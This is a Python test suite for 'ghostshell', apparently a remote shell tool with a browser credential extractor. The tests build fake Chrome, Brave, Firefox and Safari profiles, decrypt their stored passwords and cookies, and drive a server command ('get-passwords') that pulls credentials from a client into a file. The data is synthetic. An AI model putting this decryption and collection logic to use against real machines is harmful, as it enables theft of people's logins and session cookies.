import asyncio
import base64
import json
import os
import socket
import sqlite3
import struct
import threading
from pathlib import Path
from unittest.mock import AsyncMock, MagicMock, patch

import secretstorage
from Crypto.Cipher import AES, DES3
from Crypto.Hash import SHA1, SHA256
from Crypto.Protocol.KDF import PBKDF2
from Crypto.Util.asn1 import DerObjectId, DerOctetString, DerSequence

from ghostshell.core.client import Client
from ghostshell.core.server import Server
from ghostshell.payloads.browser_extractor import BrowserPasswordExtractor
from ghostshell.payloads.browser_extractor.darwin import (
    MacOSBrowserExtractor,
    parse_binary_cookies,
)
from ghostshell.payloads.browser_extractor.linux import LinuxBrowserExtractor
from ghostshell.payloads.browser_extractor.windows import WindowsBrowserExtractor
from ghostshell.utils.server_handlers import handle_app_specific


def _pkcs7_pad(data: bytes, block_size: int) -> bytes:
    pad = block_size - (len(data) % block_size)
    return data + bytes([pad] * pad)


def _encrypt_linux_v10(plaintext: str, key_str: str = "peanuts") -> bytes:
    derived = PBKDF2(key_str, b"saltysalt", 16, count=1)
    cipher = AES.new(derived, AES.MODE_CBC, IV=b" " * 16)
    return b"v10" + cipher.encrypt(_pkcs7_pad(plaintext.encode("utf-8"), 16))


def _create_chromium_profile(
    profile_dir: Path,
    username: str,
    password: str,
    url: str,
    cookie_name: str,
    cookie_val: str,
) -> None:
    (profile_dir / "Network").mkdir(parents=True, exist_ok=True)

    db = sqlite3.connect(profile_dir / "Login Data")
    db.execute(
        "CREATE TABLE logins (origin_url TEXT, action_url TEXT, username_value TEXT, "
        "password_value BLOB, date_created INT, date_last_used INT)"
    )
    db.execute(
        "INSERT INTO logins VALUES (?, ?, ?, ?, ?, ?)",
        (
            "https://example.com",
            "https://example.com/login",
            username,
            _encrypt_linux_v10(password),
            13300000000000000,
            13300000000000000,
        ),
    )
    db.commit()
    db.close()

    db = sqlite3.connect(profile_dir / "History")
    db.execute(
        "CREATE TABLE urls (url TEXT, title TEXT, visit_count INT, last_visit_time INT)"
    )
    db.execute(
        "INSERT INTO urls VALUES (?, ?, ?, ?)", (url, "Title", 3, 13300000000000000)
    )
    db.commit()
    db.close()

    db = sqlite3.connect(profile_dir / "Network" / "Cookies")
    db.execute(
        "CREATE TABLE cookies (host_key TEXT, name TEXT, path TEXT, "
        "encrypted_value BLOB, expires_utc INT)"
    )
    db.execute(
        "INSERT INTO cookies VALUES (?, ?, ?, ?, ?)",
        (
            ".example.com",
            cookie_name,
            "/",
            _encrypt_linux_v10(cookie_val),
            13300000000000000,
        ),
    )
    db.commit()
    db.close()


def test_linux_multi_profile_snap_flatpak_and_additional_paths(tmp_path: Path) -> None:
    ext = LinuxBrowserExtractor()
    ext._home_path = tmp_path
    ext._config_path = tmp_path / ".config"

    # Standard ~/.config Chrome with Default + Profile 1
    chrome_base = ext._config_path / "google-chrome"
    chrome_base.mkdir(parents=True)
    (chrome_base / "Local State").write_text("{}", encoding="utf-8")
    _create_chromium_profile(
        chrome_base / "Default", "u_def", "p_def", "https://def.test", "c_def", "v_def"
    )
    _create_chromium_profile(
        chrome_base / "Profile 1", "u_p1", "p_p1", "https://p1.test", "c_p1", "v_p1"
    )

    # Snap Chromium profile
    snap_base = tmp_path / "snap" / "chromium" / "common" / "chromium"
    snap_base.mkdir(parents=True)
    (snap_base / "Local State").write_text("{}", encoding="utf-8")
    _create_chromium_profile(
        snap_base / "Profile 2",
        "u_snap",
        "p_snap",
        "https://snap.test",
        "c_snap",
        "v_snap",
    )

    # Custom additional path directory
    custom_dir = tmp_path / "portable-chrome"
    custom_dir.mkdir()
    (custom_dir / "Local State").write_text("{}", encoding="utf-8")
    _create_chromium_profile(
        custom_dir / "Work", "u_work", "p_work", "https://work.test", "c_work", "v_work"
    )

    # Flatpak Brave profile + explicit file-level additional_paths
    flatpak_brave = (
        tmp_path
        / ".var"
        / "app"
        / "com.brave.Browser"
        / "config"
        / "BraveSoftware"
        / "Brave-Browser"
    )
    flatpak_brave.mkdir(parents=True)
    (flatpak_brave / "Local State").write_text("{}", encoding="utf-8")
    _create_chromium_profile(
        flatpak_brave / "Default",
        "u_brave",
        "p_brave",
        "https://brave.test",
        "c_brave",
        "v_brave",
    )

    standalone_dir = tmp_path / "isolated_files"
    _create_chromium_profile(
        standalone_dir, "u_iso", "p_iso", "https://iso.test", "c_iso", "v_iso"
    )
    explicit_state = tmp_path / "Local State"
    explicit_state.write_text("{}", encoding="utf-8")

    with patch.object(ext, "get_encryption_key", return_value=b"peanuts"):
        chrome_pw = ext.extract(
            "Chrome",
            additional_paths=[
                custom_dir,
                explicit_state,
                standalone_dir / "Login Data",
            ],
        )
        chromium_hist = ext.extract_history("Chromium")
        brave_pw = ext.extract("Brave")
        chrome_cookies = ext.extract_cookies("Chrome", additional_paths=[custom_dir])

    assert {r["profile"]: r["username"] for r in chrome_pw} == {
        "Default": "u_def",
        "Profile 1": "u_p1",
        "Work": "u_work",
        "isolated_files": "u_iso",
    }
    assert {r["profile"]: r["username"] for r in brave_pw} == {"Default": "u_brave"}
    assert {r["profile"]: r["url"] for r in chromium_hist} == {
        "Profile 2": "https://snap.test"
    }
    assert {r["profile"]: r["value"] for r in chrome_cookies} == {
        "Default": "v_def",
        "Profile 1": "v_p1",
        "Work": "v_work",
    }


def test_linux_get_encryption_key_closes_dbus_connection() -> None:
    real_dbus_init = secretstorage.dbus_init
    created_conns = []

    def spy_dbus_init():
        conn = real_dbus_init()
        created_conns.append(conn)
        return conn

    fake_item = MagicMock()
    fake_item.get_label.return_value = "Chrome Safe Storage"
    fake_item.get_secret.return_value = b"keyring_secret"
    fake_collection = MagicMock()
    fake_collection.get_all_items.return_value = [fake_item]

    ext = LinuxBrowserExtractor()
    with (
        patch("secretstorage.dbus_init", side_effect=spy_dbus_init),
        patch("secretstorage.get_default_collection", return_value=fake_collection),
    ):
        assert ext.get_encryption_key(Path("/unused/Local State")) == b"keyring_secret"

    assert len(created_conns) == 1
    assert created_conns[0].sock is None or created_conns[0].sock.fileno() == -1


def _build_synthetic_firefox_profile(profile_dir: Path) -> None:
    profile_dir.mkdir(parents=True, exist_ok=True)
    global_salt = b"0123456789abcdef"
    entry_salt = b"fedcba9876543210"
    iterations = 1
    master_key = b"123456789012345678901234"  # 24 bytes for 3DES
    iv_14 = b"abcdefghijklmn"
    iv_16 = b"\x04\x0e" + iv_14

    k = SHA1.new(global_salt).digest()
    derived = PBKDF2(k, entry_salt, dkLen=32, count=iterations, hmac_hash_module=SHA256)
    enc_master = AES.new(derived, AES.MODE_CBC, iv_16).encrypt(
        _pkcs7_pad(master_key, 16)
    )

    kdf_seq = DerSequence(
        [
            DerObjectId("1.2.840.113549.1.5.12").encode(),
            DerSequence([DerOctetString(entry_salt).encode(), iterations, 32]).encode(),
        ]
    )
    enc_seq = DerSequence(
        [
            DerObjectId("2.16.840.1.101.3.4.1.42").encode(),
            DerOctetString(iv_14).encode(),
        ]
    )
    algo_seq = DerSequence(
        [
            DerObjectId("1.2.840.113549.1.5.13").encode(),
            DerSequence([kdf_seq.encode(), enc_seq.encode()]).encode(),
        ]
    )
    a11 = DerSequence([algo_seq.encode(), DerOctetString(enc_master).encode()]).encode()

    db = sqlite3.connect(profile_dir / "key4.db")
    db.execute("CREATE TABLE metadata (id TEXT, item1 BLOB, item2 BLOB)")
    db.execute("INSERT INTO metadata VALUES ('password', ?, ?)", (global_salt, b""))
    db.execute("CREATE TABLE nssPrivate (a11 BLOB, a102 BLOB)")
    db.execute("INSERT INTO nssPrivate VALUES (?, ?)", (a11, b"slot"))
    db.commit()
    db.close()

    def enc_3des(text: str) -> str:
        iv8 = b"12345678"
        ct = DES3.new(master_key, DES3.MODE_CBC, iv8).encrypt(
            _pkcs7_pad(text.encode("utf-8"), 8)
        )
        inner_algo = DerSequence(
            [
                DerObjectId("1.2.840.113549.1.12.5.1.3").encode(),
                DerOctetString(iv8).encode(),
            ]
        )
        outer = DerSequence(
            [
                DerOctetString(b"keyid").encode(),
                inner_algo.encode(),
                DerOctetString(ct).encode(),
            ]
        )
        return base64.b64encode(outer.encode()).decode("ascii")

    (profile_dir / "logins.json").write_text(
        json.dumps(
            {
                "logins": [
                    {
                        "hostname": "https://ff.test",
                        "formSubmitURL": "https://ff.test/login",
                        "encryptedUsername": enc_3des("ff_user"),
                        "encryptedPassword": enc_3des("ff_pass"),
                        "timeCreated": 1700000000000,
                        "timeLastUsed": 1700000100000,
                    }
                ]
            }
        ),
        encoding="utf-8",
    )

    db = sqlite3.connect(profile_dir / "places.sqlite")
    db.execute(
        "CREATE TABLE moz_places (url TEXT, title TEXT, visit_count INT, last_visit_date INT)"
    )
    db.execute(
        "INSERT INTO moz_places VALUES (?, ?, ?, ?)",
        ("https://ff.test/home", "FF Home", 7, 1700000000000000),
    )
    db.commit()
    db.close()

    db = sqlite3.connect(profile_dir / "cookies.sqlite")
    db.execute(
        "CREATE TABLE moz_cookies (host TEXT, name TEXT, path TEXT, value TEXT, expiry INT)"
    )
    db.execute(
        "INSERT INTO moz_cookies VALUES (?, ?, ?, ?, ?)",
        (".ff.test", "ff_sid", "/", "ff_cookie", 1800000000),
    )
    db.commit()
    db.close()


def test_firefox_passwords_history_cookies_across_profiles(tmp_path: Path) -> None:
    ext = LinuxBrowserExtractor()
    ext._home_path = tmp_path
    ext._config_path = tmp_path / ".config"

    ff_profile = (
        tmp_path
        / "snap"
        / "firefox"
        / "common"
        / ".mozilla"
        / "firefox"
        / "abc.default-release"
    )
    _build_synthetic_firefox_profile(ff_profile)

    pw = ext.extract("Firefox")
    hist = ext.extract_history("Firefox")
    cookies = ext.extract_cookies("Firefox")

    assert len(pw) == 1
    assert pw[0]["profile"] == "abc.default-release"
    assert pw[0]["username"] == "ff_user"
    assert pw[0]["password"] == "ff_pass"

    assert len(hist) == 1 and hist[0]["url"] == "https://ff.test/home"
    assert len(cookies) == 1 and cookies[0]["value"] == "ff_cookie"


def _build_binary_cookies(host: str, name: str, path: str, value: str) -> bytes:
    strings = (
        host.encode("utf-8")
        + b"\x00"
        + name.encode("utf-8")
        + b"\x00"
        + path.encode("utf-8")
        + b"\x00"
        + value.encode("utf-8")
        + b"\x00"
    )
    url_off = 56
    name_off = url_off + len(host.encode("utf-8")) + 1
    path_off = name_off + len(name.encode("utf-8")) + 1
    val_off = path_off + len(path.encode("utf-8")) + 1
    c_size = 56 + len(strings)
    cookie_rec = (
        struct.pack("<4I", c_size, 0, 0, 0)
        + struct.pack("<4I", url_off, name_off, path_off, val_off)
        + b"\x00" * 8
        + struct.pack("<dd", 700000000.0, 690000000.0)
        + strings
    )
    page_header = struct.pack("<III", 0x00000100, 1, 16) + b"\x00" * 4
    page = page_header + cookie_rec
    return b"cook" + struct.pack(">II", 1, len(page)) + page


def test_safari_history_and_binary_cookies(tmp_path: Path) -> None:
    raw = _build_binary_cookies(".apple.com", "saf", "/", "saf_val")
    parsed = parse_binary_cookies(raw)
    assert len(parsed) == 1
    assert parsed[0]["host"] == ".apple.com"
    assert parsed[0]["name"] == "saf"
    assert parsed[0]["value"] == "saf_val"

    mac = MacOSBrowserExtractor()
    mac._home = tmp_path
    safari_dir = tmp_path / "Library" / "Safari"
    safari_dir.mkdir(parents=True)
    db = sqlite3.connect(safari_dir / "History.db")
    db.execute("CREATE TABLE history_items (id INT, url TEXT, visit_count INT)")
    db.execute(
        "CREATE TABLE history_visits (history_item INT, title TEXT, visit_time REAL)"
    )
    db.execute("INSERT INTO history_items VALUES (1, 'https://safari.test', 4)")
    db.execute("INSERT INTO history_visits VALUES (1, 'Safari Test', 700000000.0)")
    db.commit()
    db.close()

    cookies_dir = tmp_path / "Library" / "Cookies"
    cookies_dir.mkdir(parents=True)
    (cookies_dir / "Cookies.binarycookies").write_bytes(raw)

    hist = mac.extract_history("Safari")
    cookies = mac.extract_cookies("Safari")
    assert len(hist) == 1 and hist[0]["url"] == "https://safari.test"
    assert len(cookies) == 1 and cookies[0]["value"] == "saf_val"


def test_windows_multi_profile_discovery(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("USERPROFILE", str(tmp_path))
    monkeypatch.setenv("APPDATA", str(tmp_path / "AppData" / "Roaming"))
    win = WindowsBrowserExtractor()
    chrome_ud = tmp_path / "AppData" / "Local" / "Google" / "Chrome" / "User Data"
    chrome_ud.mkdir(parents=True)
    (chrome_ud / "Local State").write_text("{}", encoding="utf-8")
    _create_chromium_profile(
        chrome_ud / "Default", "w_def", "pw", "https://w1.test", "wc", "wv"
    )
    _create_chromium_profile(
        chrome_ud / "Profile 3", "w_p3", "pw3", "https://w3.test", "wc3", "wv3"
    )

    hist = win.extract_history("Chrome")
    assert {r["profile"]: r["url"] for r in hist} == {
        "Default": "https://w1.test",
        "Profile 3": "https://w3.test",
    }


def test_browser_factory_and_e2e_flags(tmp_path: Path) -> None:
    lin = LinuxBrowserExtractor()
    lin._home_path = tmp_path
    lin._config_path = tmp_path / ".config"
    chrome_base = lin._config_path / "google-chrome"
    chrome_base.mkdir(parents=True)
    (chrome_base / "Local State").write_text("{}", encoding="utf-8")
    _create_chromium_profile(
        chrome_base / "Profile 1", "u1", "p1", "https://u1.test", "c1", "v1"
    )

    bpe = BrowserPasswordExtractor()
    with (
        patch.object(bpe, "_get_extractor", return_value=lin),
        patch.object(lin, "get_encryption_key", return_value=b"peanuts"),
    ):
        res = bpe.extract_passwords(browsers=["chrome"])
        assert list(res.keys()) == ["Chrome"]
        assert res["Chrome"][0]["profile"] == "Profile 1"

    # End-to-end socketpair with --browser and --output
    srv_sock, cli_sock = socket.socketpair()
    srv = Server("127.0.0.1", 0)
    cli = Client("127.0.0.1", 0, no_stdout=True)
    cli.socket = cli_sock

    def client_step() -> None:
        req = cli.read_json(cli.socket)
        cli._handle_app_specific_commands(req["content"])

    out_file = tmp_path / "saved" / "creds.json"
    t = threading.Thread(target=client_step)
    t.start()

    with (
        patch(
            "ghostshell.core.client.BrowserPasswordExtractor.extract_passwords",
            return_value={"Chrome": [{"profile": "Profile 1", "username": "u1"}]},
        ) as mock_extract,
        patch(
            "ghostshell.utils.server_handlers.text_prompt", new=AsyncMock()
        ) as mock_prompt,
    ):
        asyncio.run(
            handle_app_specific(
                srv,
                srv_sock,
                f"get-passwords --browser chrome --output {out_file}",
            )
        )
        t.join(timeout=5)
        mock_prompt.assert_not_awaited()
        mock_extract.assert_called_once_with(browsers=["chrome"], additional_paths=None)
        assert json.loads(out_file.read_text(encoding="utf-8")) == {
            "Chrome": [{"profile": "Profile 1", "username": "u1"}]
        }

    out_interactive = tmp_path / "saved" / "interactive_hist.json"
    t2 = threading.Thread(target=client_step)
    t2.start()
    with (
        patch(
            "ghostshell.core.client.BrowserPasswordExtractor.extract_history",
            return_value={"Firefox": [{"profile": "def", "url": "https://ff.test"}]},
        ) as mock_hist,
        patch(
            "ghostshell.utils.server_handlers.select_prompt",
            new=AsyncMock(return_value="history"),
        ),
        patch(
            "ghostshell.utils.server_handlers.text_prompt", new=AsyncMock()
        ) as mock_prompt2,
    ):
        asyncio.run(
            handle_app_specific(
                srv,
                srv_sock,
                f"get-browser --browsers firefox -out {out_interactive}",
            )
        )
        t2.join(timeout=5)
        mock_prompt2.assert_not_awaited()
        mock_hist.assert_called_once_with(browsers=["firefox"], additional_paths=None)
        assert json.loads(out_interactive.read_text(encoding="utf-8")) == {
            "Firefox": [{"profile": "def", "url": "https://ff.test"}]
        }

    srv.shutdown()
    cli_sock.close()
    assert not os.path.exists("TempPasswordDB_Chrome_0.db")
